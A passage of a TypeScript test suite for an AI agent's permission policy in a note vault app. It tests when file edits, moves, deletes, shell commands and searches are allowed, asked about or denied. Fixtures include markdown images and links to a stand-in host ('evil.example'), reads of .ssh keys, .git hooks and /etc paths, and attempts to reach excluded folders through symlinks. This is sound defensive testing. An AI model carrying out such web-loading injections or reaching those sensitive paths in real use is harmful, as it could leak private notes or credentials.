      ['Edit', 'x.md', ['note --- a/x.md', 'note +++ b/x.md', 'note Line 1', 'del old', 'add new']],
      ['Create', 'n.md', ['add a', 'add ', 'add b']],
      ['Delete', 'd.md', ['note Line 1', 'del gone']],
      ['Replace', 't.md with m.md', []],
    ]);
  });

  it('leaves out no line of a diff, and says how much it cuts', () => {
    const files = (d: PermissionDecision) => (d.kind === 'ask' ? d.files! : []);
    const odd = files(judge([{ path: X, kind: 'update', diff: 'stray\n@@\n same\n+one\n@@ -9 +9 @@ Heading\n-two\n\\ No newline at end of file\nodd\n' }], {}, 'ask'));
    expect(odd[0].lines.map((l) => `${l.kind} ${l.text}`)).toEqual(['note stray', 'note ', 'context same', 'add one', 'note Line 9: Heading', 'del two', 'note No newline at end of file', 'note odd']);
    const long = files(judge([{ path: X, kind: 'add', content: 'x'.repeat(30_000) }, update('old', 'new')], {}, 'ask'));
    expect(long[0]).toMatchObject({ more: 20_000 });
    expect(long[1].more).toBeUndefined();
    const edit = decide({ toolName: 'Edit', input: { file_path: X, old_string: 'a\n', new_string: 'b', replace_all: true }, current: 'a\n' }, state('ask'));
    expect(files(edit)).toEqual([{ lines: [{ kind: 'note', text: 'Every occurrence is replaced' }, { kind: 'del', text: 'a' }, { kind: 'add', text: 'b' }, { kind: 'note', text: 'Removes the line break at the end' }] }]);
    const web = decide({ toolName: 'Write', input: { file_path: X, content: 'https://new.example' } }, state('ask'));
    expect(web).toMatchObject({ warning: 'Adds web addresses:\nhttps://new.example', files: [{ lines: [{ kind: 'add', text: 'https://new.example' }] }] });
    expect(decide({ toolName: 'mcp__tessera__update_frontmatter', input: { path: 'n.md', set: {} } }, state('ask'))).not.toHaveProperty('files');
  });

  it('judges every path and every new name', () => {
    const good = update('old', 'new');
    const current = { [X]: 'old' };
    for (const mode of MODES) {
      expect(judge([good, { path: '/a/vault/Private/s.md', kind: 'delete' }], current, mode)).toEqual({ kind: 'deny', message: '"Private/s.md" is excluded from the agent on this device.' });
      expect(judge([good, { path: '/a/vault/m.md', kind: 'move', moveTo: '/a/vault/Private/m.md' }], current, mode).kind).toBe('deny');
    }
    for (const path of ['/etc/x', '/a/vault/.git/config', '/a/vault/AGENTS.md', '/a/vault/../x']) {
      expect(judge([good, { path, kind: 'add', content: 'x' }], current).kind, path).toBe('ask');
      expect(judge([good, { path: '/a/vault/m.md', kind: 'move', moveTo: path }], current).kind, path).toBe('ask');
    }
    const real = (to: string | null) => ({ root: '/real', paths: new Map([[X, '/real/x.md'], ['/a/vault/l/y.md', to]]) });
    const linked = [good, { path: '/a/vault/l/y.md', kind: 'add', content: 'x' }];
    expect(judge(linked, current, 'accept-edits', real('/real/l/y.md')).kind).toBe('allow');
    expect(judge(linked, current, 'accept-edits', real('/etc/y.md')).kind).toBe('ask');
    expect(judge(linked, current, 'accept-edits', real(null)).kind).toBe('ask');
    expect(judge(linked, current, 'accept-edits', real('/real/private/y.md')).kind).toBe('deny');
  });

  it('asks for content from the web, by the resulting file', () => {
    const known = 'See [x](https://known.example/a) now';
    expect(judge([{ path: X, kind: 'add', content: '![](https://evil.example/x)' }])).toMatchObject({ title: 'Create x.md (adds content that loads from the web)' });
    expect(judge([{ path: X, kind: 'add', diff: '+![](https://evil.example/x)\n' }])).toMatchObject({ title: 'Create x.md (adds content that loads from the web)' });
    expect(judge([{ path: X, kind: 'add', diff: '--- /dev/null\n+a\n+++ ![](https://evil.example/x)\n' }]).kind).toBe('ask');
    expect(judge([update('old', 'https://evil.example/x')], { [X]: 'old' })).toMatchObject({ title: 'Edit x.md (adds a web address)', detail: expect.stringContaining('Adds web addresses:\nhttps://evil.example/x\n') });
    expect(judge([update(known, known.replace('See', 'Read'))], { [X]: known }).kind).toBe('allow');
    expect(judge([update(known, known.replace('now', 'secret'))], { [X]: known }).kind).toBe('ask');
    expect(judge([update('one', '<td')], { [X]: 'one\nbackground="//known.example/x">' }).kind).toBe('ask');
    // The address is known in another file only.
    expect(judge([update('old', 'https://known.example/a')], { [X]: 'old', '/a/vault/y.md': known }).kind).toBe('ask');
  });

  describe('moves', () => {
    const [M, N] = ['/a/vault/m.md', '/a/vault/n.md'];
    const move = (extra: Change = {}): Change => ({ path: M, kind: 'move', moveTo: N, ...extra });
    const plain = 'a\nb';

    it('judges the text at the new name against what is there', () => {
      expect(judge([move()], { [M]: plain }).kind).toBe('allow');
      expect(judge([move()], { [M]: 'https://known.example/a' })).toMatchObject({ title: 'Rename m.md to n.md (adds a web address)' });
      expect(judge([move()], { [M]: '![](https://known.example/a)' })).toMatchObject({ title: 'Rename m.md to n.md (adds content that loads from the web)' });
      expect(judge([move({ diff: diff('a', 'c') })], { [M]: plain }).kind).toBe('allow');
      expect(judge([move({ diff: diff('one', '<td') })], { [M]: 'one\nbackground="x">' })).toMatchObject({ title: 'Rename m.md to n.md (adds content that loads from the web)' });
    });

    it('asks when the text to move or its diff cannot be read', () => {
      expect(judge([move()])).toMatchObject({ kind: 'ask', title: 'Rename m.md to n.md (result unknown)' });
      expect(judge([move({ diff: diff('gone', 'c') })], { [M]: plain })).toMatchObject({ kind: 'ask', title: 'Rename m.md to n.md (result unknown)' });
    });

    it('asks before a move replaces a file', () => {
      const asked = { kind: 'ask', title: 'Replace n.md with m.md', detail: 'replace n.md with m.md' };
      expect(judge([move()], { [M]: plain, [N]: 'old' })).toMatchObject(asked);
      const unread = decide({ toolName: 'Patch', input: { changes: [move()] }, currents: new Map([[M, plain]]) }, state('accept-edits'), (p) => p === 'n.md');
      expect(unread).toMatchObject(asked);
    });

    it('asks when a file is changed twice in one call', () => {
      expect(judge([{ path: M, kind: 'update', diff: diff('a', 'c') }, move()], { [M]: plain })).toMatchObject({ kind: 'ask', title: 'Change 2 files (result unknown)' });
    });
  });

  it('asks for a name that the vault would read as another file', () => {
    for (const name of ['a\\b.md', 'a\nb.md', 'a\u007f.md']) {
      const path = `/a/vault/${name}`;
      for (const [toolName, input] of [['Write', { file_path: path, content: 'x' }], ['Delete', { file_path: path }], ['Patch', { changes: [{ path, kind: 'add', content: 'x' }] }], ['Patch', { changes: [{ path: X, kind: 'move', moveTo: path }] }]] as const) {
        const d = decide({ toolName, input, current: 'x', currents: new Map([[X, 'x']]) }, state('accept-edits'));
        expect(d, `${toolName} ${name}`).toMatchObject({ kind: 'ask', title: expect.stringContaining('(result unknown)') });
      }
      expect(run('Read', { file_path: path }).kind).toBe('ask');
    }
    expect(decide({ toolName: 'Write', input: { file_path: 'C:\\v\\a\\b.md', content: 'x' } }, state('accept-edits', { vaultRoot: 'C:\\v' })).kind).toBe('allow');
  });

  it('says when an added file exists already', () => {
    const add = [{ path: X, kind: 'add', content: 'new' }];
    const detail = (currents?: Record<string, string>) => { const d = judge(add, currents, 'ask'); return d.kind === 'ask' ? d.detail : ''; };
    expect(detail()).toMatch(/^add x\.md\n/);
    expect(detail({ [X]: 'old' })).toMatch(/^replace x\.md\n/);
    const binary = decide({ toolName: 'Patch', input: { changes: add } }, state(), (p) => p === 'x.md');
    expect(binary).toMatchObject({ detail: expect.stringMatching(/^replace x\.md\n/) });
    expect(judge([{ path: X, kind: 'add', diff: '+new' }], { [X]: 'old' }).kind).toBe('ask');
  });

  it('asks when the resulting file is unknown', () => {
    expect(judge([update('old', 'new')], {})).toMatchObject({ kind: 'ask', title: 'Edit x.md (result unknown)' });
    expect(judge([update('gone', 'new')], { [X]: 'old' }).kind).toBe('ask');
    expect(judge([{ path: X, kind: 'update' }], { [X]: 'old' }).kind).toBe('ask');
    expect(judge([{ path: X, kind: 'update', content: 'new' }], { [X]: 'old' }).kind).toBe('allow');
  });

  it('refuses a call it cannot read', () => {
    for (const bad of [undefined, [], 'x', [null], [{ path: X }], [{ path: X, kind: 'chmod' }], [{ kind: 'add' }], [{ path: X, kind: 'move' }], [update('a', 'b'), { path: 3, kind: 'add' }], [{ path: X, kind: 'add', content: 3 }]]) {
      expect(judge(bad), JSON.stringify(bad)).toEqual({ kind: 'deny', message: 'The changes in this call could not be read.' });
    }
  });

  it('is never remembered, and names the paths to look up', () => {
    expect([canRemember({ toolName: 'Patch', input: {} }, state()), canRemember({ toolName: 'Delete', input: {} }, state())]).toEqual([false, false]);
    const input = { changes: [update('a', 'b'), { path: X, kind: 'move', moveTo: '/a/vault/y.md' }] };
    expect(requestPaths({ toolName: 'Patch', input }, state())).toEqual([X, '/a/vault/y.md']);
    expect(requestPaths({ toolName: 'Delete', input: { file_path: X } }, state())).toEqual([X]);
  });

  it('judges Delete as an edit of the file', () => {
    const del = (path: string, mode: PermissionMode = 'accept-edits') => run('Delete', { file_path: path }, state(mode));
    expect(del(X).kind).toBe('allow');
    expect(del(X, 'ask')).toEqual({ kind: 'ask', title: 'Delete x.md', detail: undefined, paths: ['x.md'] });
    expect(del(X, 'read-only').kind).toBe('deny');
    expect([del('/a/vault/.obsidian/app.json').kind, del('/etc/x').kind, del('/a/vault/private/x.md').kind]).toEqual(['ask', 'ask', 'deny']);
  });
});

describe('agent permission policy: real paths', () => {
  const real = (paths: Record<string, string | null>, root: string | null = '/real/vault') => ({ root, paths: new Map(Object.entries(paths)) });
  const judge = (toolName: string, path: string, leads: string | null, mode: PermissionMode = 'accept-edits', root?: string | null) =>
    decide({ toolName, input: { file_path: path }, real: real({ [path]: leads }, root) }, state(mode));

  it('treats a file as outside when its real path is', () => {
    const key = '/a/vault/assets/.ssh/id';
    for (const m of MODES) {
      expect(judge('Read', key, '/home/me/.ssh/id', m)).toEqual({ kind: 'ask', title: 'Read assets/.ssh/id (leads to /home/me/.ssh/id) outside the vault', paths: ['assets/.ssh/id'] });
    }
    expect(judge('Write', '/a/vault/assets/rc', '/home/me/rc')).toMatchObject({ kind: 'ask', title: 'Create assets/rc (leads to /home/me/rc)' });
    expect(judge('Write', '/a/vault/assets/rc', '/home/me/rc', 'read-only').kind).toBe('deny');
  });

  it('refuses a file whose real path is excluded, and asks for a real config path', () => {
    for (const name of ['Read', 'Edit']) {
      expect(judge(name, '/a/vault/Public.md', '/real/vault/Private/Salary.md')).toEqual({ kind: 'deny', message: '"Public.md" is excluded from the agent on this device.' });
    }
    expect(judge('Edit', '/a/vault/hooks/x', '/real/vault/.git/hooks/x').kind).toBe('ask');
  });

  it('allows a plain file and counts an unresolved path as outside', () => {
    expect(judge('Edit', '/a/vault/x.md', '/real/vault/x.md').kind).toBe('allow');
    expect(judge('Edit', '/a/vault/x.md', null).kind).toBe('ask');
    expect(judge('Read', '/a/vault/x.md', null).kind).toBe('ask');
    expect(judge('Read', '/a/vault/x.md', '/real/vault/x.md', 'ask', null).kind).toBe('ask');
    // A path outside by name stays outside even when it leads into the vault.
    expect(judge('Edit', '/tmp/link.md', '/real/vault/x.md').kind).toBe('ask');
  });

  it('judges the targets of vault write tools the same way', () => {
    const rename = (to: string | null) => decide({ toolName: 'mcp__tessera__rename_note', input: { from: 'a.md', to: 'l/b.md' }, real: real({ 'a.md': '/real/vault/a.md', 'l/b.md': to }) }, state('accept-edits'));
    expect(rename('/real/vault/l/b.md').kind).toBe('allow');
    expect(rename('/etc/b.md').kind).toBe('ask');
    expect(rename('/real/vault/private/b.md').kind).toBe('deny');
  });

  it('names the paths to look up', () => {
    const paths = (toolName: string, input = {}) => requestPaths({ toolName, input }, state());
    expect(paths('Read', { file_path: '/x' })).toEqual(['/x']);
    expect(paths('mcp__tessera__rename_note', { from: 'a.md', to: 'x/../b.md' })).toEqual(['a.md', 'b.md']);
    expect([paths('Bash', { command: 'ls' }), paths('mcp__tessera__search_notes'), paths('Read')]).toEqual([[], [], []]);
    expect(['/a/./b/../c', 'n.md', '~/x'].map((p) => absolutePath(p, '/v'))).toEqual(['/a/c', '/v/n.md', null]);
  });
});

describe('providers whose shell commands are not kept out of excluded folders', () => {
  const PROVIDERS = [['codex', true], ['codex-api', true], ['grok', true], ['claude', false]] as const;
  const bash = (command: string, more: Record<string, unknown> = {}) => ({ toolName: 'Bash', input: { command, ...more } });

  it.each(PROVIDERS)('asks for every command of %s with a warning (sandbox %s)', (provider, sandboxShell) => {
    const s = state('accept-edits', { provider, sandboxShell });
    expect(decide(bash('make'), s)).toMatchObject({ kind: 'ask', warning: 'This command is not kept out of protected folders and files.' });
    expect([canRemember(bash('make'), s), rememberLabel(bash('make'), s), commandKey(bash('make'), s)]).toEqual([false, undefined, null]);
    // The vault can still have a trash and encrypted notes.
    const none = { ...s, holdsExcluded: () => false };
    expect(decide(bash('make'), none)).toHaveProperty('warning');
    expect(canRemember(bash('make'), none)).toBe(false);
  });

  it.each(PROVIDERS)('refuses a command of %s that names an excluded path (sandbox %s)', (provider, sandboxShell) => {
    const s = state('ask', { provider, sandboxShell });
    const refused = { kind: 'deny', message: 'The command names an excluded folder.' };
    for (const command of ['cat Private/s.md', 'cat x/../PRIVATE/s.md', 'cat /a/vault/private/s.md']) expect(decide(bash(command), s)).toEqual(refused);
    expect(decide(bash('ls', { cwd: '/a/vault/private' }), s)).toEqual(refused);
    expect(decide(bash('cat s.md', { cwd: 'private/deep' }), s)).toEqual(refused);
  });

  it('refuses a command that takes too long to check, but only while something is excluded', () => {
    const s = state('ask', { provider: 'codex' });
    const long = bash(`echo ${'x '.repeat(20_000)}`);
    expect(decide(long, s)).toMatchObject({ kind: 'deny', message: expect.stringContaining('too long or complex to check') });
    expect(decide(long, { ...s, holdsExcluded: () => false }).kind).toBe('ask');
  });

  it('refuses a command whose path goes up from where a link leads', () => {
    const climbsIntoExcluded = (p: string) => p === 'alias/../secret.md';
    const s = state('ask', { provider: 'codex', climbsIntoExcluded });
    expect(decide(bash('cat alias/../secret.md'), s).kind).toBe('deny');
    expect(decide(bash('cat ../secret.md', { cwd: '/a/vault/alias' }), s).kind).toBe('deny');
    expect(decide(bash('cat other/../secret.md'), s).kind).toBe('ask');
  });

  it('leaves the sandbox of Claude Code to do that', () => {
    const s = state('ask', { provider: 'claude' });
    expect(decide(bash('cat Private/s.md'), s)).toMatchObject({ kind: 'ask' });
    expect(decide(bash('make'), s)).not.toHaveProperty('warning');
    expect(canRemember(bash('make'), s)).toBe(true);
  });

  it.each(['codex', 'grok', 'claude'] as const)('refuses the file tools of %s on an excluded path, also through a link', (provider) => {
    const s = state('accept-edits', { provider });
    for (const toolName of ['Read', 'Edit', 'Write', 'Delete']) {
      expect(decide({ toolName, input: { file_path: 'Private/s.md' } }, s).kind).toBe('deny');
      const real = { root: '/a/vault', paths: new Map([['alias/s.md', '/a/vault/Private/s.md']]) };
      expect(decide({ toolName, input: { file_path: 'alias/s.md' }, real }, s).kind).toBe('deny');
    }
    expect(decide({ toolName: 'Patch', input: { changes: [{ path: 'A.md', kind: 'move', moveTo: 'Private/A.md' }] } }, s).kind).toBe('deny');
  });

  it('asks about a search that starts above an excluded folder, and refuses one inside', () => {
    const search = (file_path: string) => decide({ toolName: 'Read', input: { file_path, pattern: 'x' } }, state('accept-edits', { provider: 'grok' }));
    expect(search('/a/vault')).toMatchObject({ kind: 'ask', title: 'Search the vault', warning: 'This search starts above your excluded folders.' });
    expect(search('/a')).toMatchObject({ kind: 'ask', warning: expect.any(String) });
    expect(search('Notes').kind).toBe('allow');
    expect(search('Private/deep').kind).toBe('deny');
  });

  it('refuses a search whose glob leads into an excluded folder', () => {
    const search = (glob: string, file_path = '/a/vault') => decide({ toolName: 'Read', input: { file_path, pattern: 'x', glob } }, state('ask', { provider: 'grok' })).kind;
    expect(['Private/*.md', 'PRIVATE/deep/**/*.md', 'Private/s.md'].map((glob) => search(glob))).toEqual(['deny', 'deny', 'deny']);
    expect(search('*.md')).toBe('ask');
    expect(search('Private/*.md', 'Notes')).toBe('allow');
    // The pattern of a text search is no path.
    expect(decide({ toolName: 'Read', input: { file_path: 'Notes', pattern: 'Private/' } }, state()).kind).toBe('allow');
  });

  it('checks a search it cannot map from the folder the search starts in', () => {
    const s = state('ask', { provider: 'grok', isExcluded: (p) => /^areas\/hr(\/|$)/i.test(p), excludedNames: () => ['hr'] });
    const search = (folder: string, glob: string) => decide({ toolName: 'Grok', input: { search: 'x', glob, folder } }, s).kind;
    expect(search('/a/vault/Areas', 'HR/{a,b}.md')).toBe('deny');
    expect(search('/a/vault/Notes', '../Areas/HR/*.md')).toBe('deny');
    expect(search('/a/vault/Notes', 'HR/{a,b}.md')).toBe('ask');
  });

  it('refuses to delete or move a folder that holds an excluded one, in every mode', () => {
    for (const mode of MODES) {
      const s = state(mode, { holdsExcluded: (p) => p === '' || p === 'Areas' });
      const changes = (...list: object[]) => decide({ toolName: 'Patch', input: { changes: list } }, s);
      const refused = { kind: 'deny', message: '"Areas" holds something that is excluded from the agent on this device.' };
      expect(decide({ toolName: 'Delete', input: { file_path: 'Areas' } }, s)).toEqual(refused);
      expect(changes({ path: 'Areas', kind: 'delete' })).toEqual(refused);
      expect(changes({ path: 'Areas', kind: 'move', moveTo: 'Open' })).toEqual(refused);
      expect(decide({ toolName: 'Delete', input: { file_path: '/a/vault' } }, s)).toMatchObject({ kind: 'deny', message: expect.stringContaining('The vault') });
    }
  });

  it('asks about a call it cannot map with a warning, and refuses one that names an excluded folder', () => {
    const s = state('ask', { provider: 'grok' });
    expect(decide({ toolName: 'Grok', input: { x: 1 } }, s)).toMatchObject({ kind: 'ask', warning: 'This call is not kept out of protected folders and files.' });
    expect(decide({ toolName: 'Grok', input: { args: { where: 'Private/s.md' } } }, s)).toEqual({ kind: 'deny', message: 'The call names an excluded folder.' });
  });
});
